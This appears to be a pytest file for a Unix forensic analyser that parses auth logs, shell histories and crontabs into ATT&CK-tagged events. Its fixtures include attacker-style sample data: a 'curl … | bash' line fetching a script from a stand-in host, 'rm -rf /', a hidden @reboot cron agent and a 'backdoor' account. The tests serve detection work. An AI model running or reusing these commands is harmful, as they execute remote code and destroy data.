# FILE: tests/test_artifacts_unix.py
import gzip
from datetime import UTC, datetime

from analizator.contracts.types import FileEntry
from analizator.detect.attack import TECHNIQUES
from analizator.plugins.standard.unix_auth import scan_authlog
from analizator.plugins.standard.unix_shell import cron_jobs, history_commands, scan_shell

MTIME = int(datetime(2024, 2, 10, tzinfo=UTC).timestamp()) * 10**9


class FakeFs:
    def __init__(self, files):
        self.files = files

    def read(self, path, offset, size):
        return self.files[path][offset:offset + size]


def run(scan, files, **kw):
    errors: list[str] = []
    entries = [FileEntry(p, i, "file", len(d), mtime_ns=MTIME) for i, (p, d) in enumerate(files.items())]
    return list(scan(FakeFs(files), entries, errors, **kw)), errors


AUTH = b"""Dec 31 23:59:58 web sshd[811]: Failed password for invalid user admin from 203.0.113.9 port 50122 ssh2
Jan  2 08:00:01 web sshd[900]: Accepted publickey for root from 198.51.100.7 port 41000 ssh2: ED25519 SHA256:x
Jan  2 08:01:00 web sudo:     anna : TTY=pts/0 ; PWD=/home/anna ; USER=root ; COMMAND=/usr/bin/apt install nmap
Jan  2 08:01:05 web sudo:      bob : 3 incorrect password attempts ; TTY=pts/1 ; PWD=/tmp ; USER=root ; COMMAND=/bin/sh
Jan  2 08:02:00 web useradd[950]: new user: name=backdoor, UID=1002, GID=1002, home=/home/backdoor, shell=/bin/bash
Jan  2 08:03:00 web su[960]: pam_unix(su-l:session): session opened for user root(uid=0) by anna(uid=1000)
Jan  2 08:04:00 web CRON[970]: pam_unix(cron:session): session closed for user root
"""
RFC = b"2024-01-05T10:00:00.250000+01:00 db sshd[12]: Invalid user test from 192.0.2.1 port 3333\n"


def test_auth_log_events_years_and_rotation():
    arts, errors = run(scan_authlog, {"/var/log/auth.log": AUTH, "/var/log/secure.1.gz": gzip.compress(RFC),
                                      "/var/log/syslog": AUTH})
    assert errors == []
    ev = [a.data["event"] for a in arts]
    assert ev == ["ssh_failed", "ssh_login", "sudo", "sudo", "user_created", "su", "ssh_invalid_user"]
    failed, login, sudo, sudo_bad, user, su, invalid = arts
    assert failed.timestamp_ns is None and failed.data["source_year_hint"] == 2023
    assert failed.data["source_time"] == "Dec 31 23:59:58"
    assert failed.data["user"] == "admin" and failed.data["ip"] == "203.0.113.9" and failed.attack == ("T1110.001",)
    assert login.data["severity"] == "medium" and login.data["method"] == "publickey" and login.attack == ("T1078",)
    assert sudo.data["command"] == "/usr/bin/apt install nmap" and sudo.data["target"] == "root"
    assert sudo_bad.data["error"] == "3 incorrect password attempts" and sudo_bad.data["user"] == "bob"
    assert user.data["user"] == "backdoor" and user.data["severity"] == "medium"
    assert su.data["target"] == "root" and su.data["user"] == "anna"
    assert invalid.timestamp_ns == int(datetime(2024, 1, 5, 9, 0, 0, tzinfo=UTC).timestamp()) * 10**9 + 250_000_000
    assert all(t in TECHNIQUES for a in arts for t in a.attack)


def test_history_formats():
    bash = "#1700000000\nls -la\nwhoami\n#1700000100\ncurl -s http://x.test/a.sh | bash\n"
    assert list(history_commands(bash)) == [(1700000000 * 10**9, "ls -la"), (None, "whoami"),
                                            (1700000100 * 10**9, "curl -s http://x.test/a.sh | bash")]
    zsh = ": 1700000200:0;echo one\\\ntwo\n: 1700000300:5;cd /tmp\n"
    assert list(history_commands(zsh)) == [(1700000200 * 10**9, "echo one\ntwo"), (1700000300 * 10**9, "cd /tmp")]
    arts, _ = run(scan_shell, {"/home/anna/.bash_history": bash.encode(), "/Users/bob/.zsh_history": zsh.encode(),
                               "/home/anna/notes.txt": b"rm -rf /"})
    assert [(a.data["user"], a.data["severity"]) for a in arts] == [
        ("anna", "info"), ("anna", "info"), ("anna", "medium"), ("bob", "info"), ("bob", "info")]
    assert arts[2].attack == ("T1059.004",)


def test_cron_system_and_user_tabs():
    system = "SHELL=/bin/sh\n# comment\n17 * * * * root cd / && run-parts --report /etc/cron.hourly\n"
    assert list(cron_jobs(system, True)) == [("17 * * * *", "cd / && run-parts --report /etc/cron.hourly", "root")]
    user = "@reboot /tmp/.x/agent\n*/5 * * * * /usr/bin/backup.sh\n"
    arts, errors = run(scan_shell, {"/etc/crontab": system.encode(), "/var/spool/cron/crontabs/anna": user.encode(),
                                    "/private/var/at/tabs/bob": b"0 9 * * 1 /bin/echo hi\n"}, history=False)
    assert errors == []
    assert [(a.data["user"], a.data["schedule"], a.data["severity"]) for a in arts] == [
        ("root", "17 * * * *", "info"), ("anna", "@reboot", "medium"), ("anna", "*/5 * * * *", "info"),
        ("bob", "0 9 * * 1", "info")]
    assert all(a.attack == ("T1053.003",) and a.timestamp_ns == MTIME for a in arts)
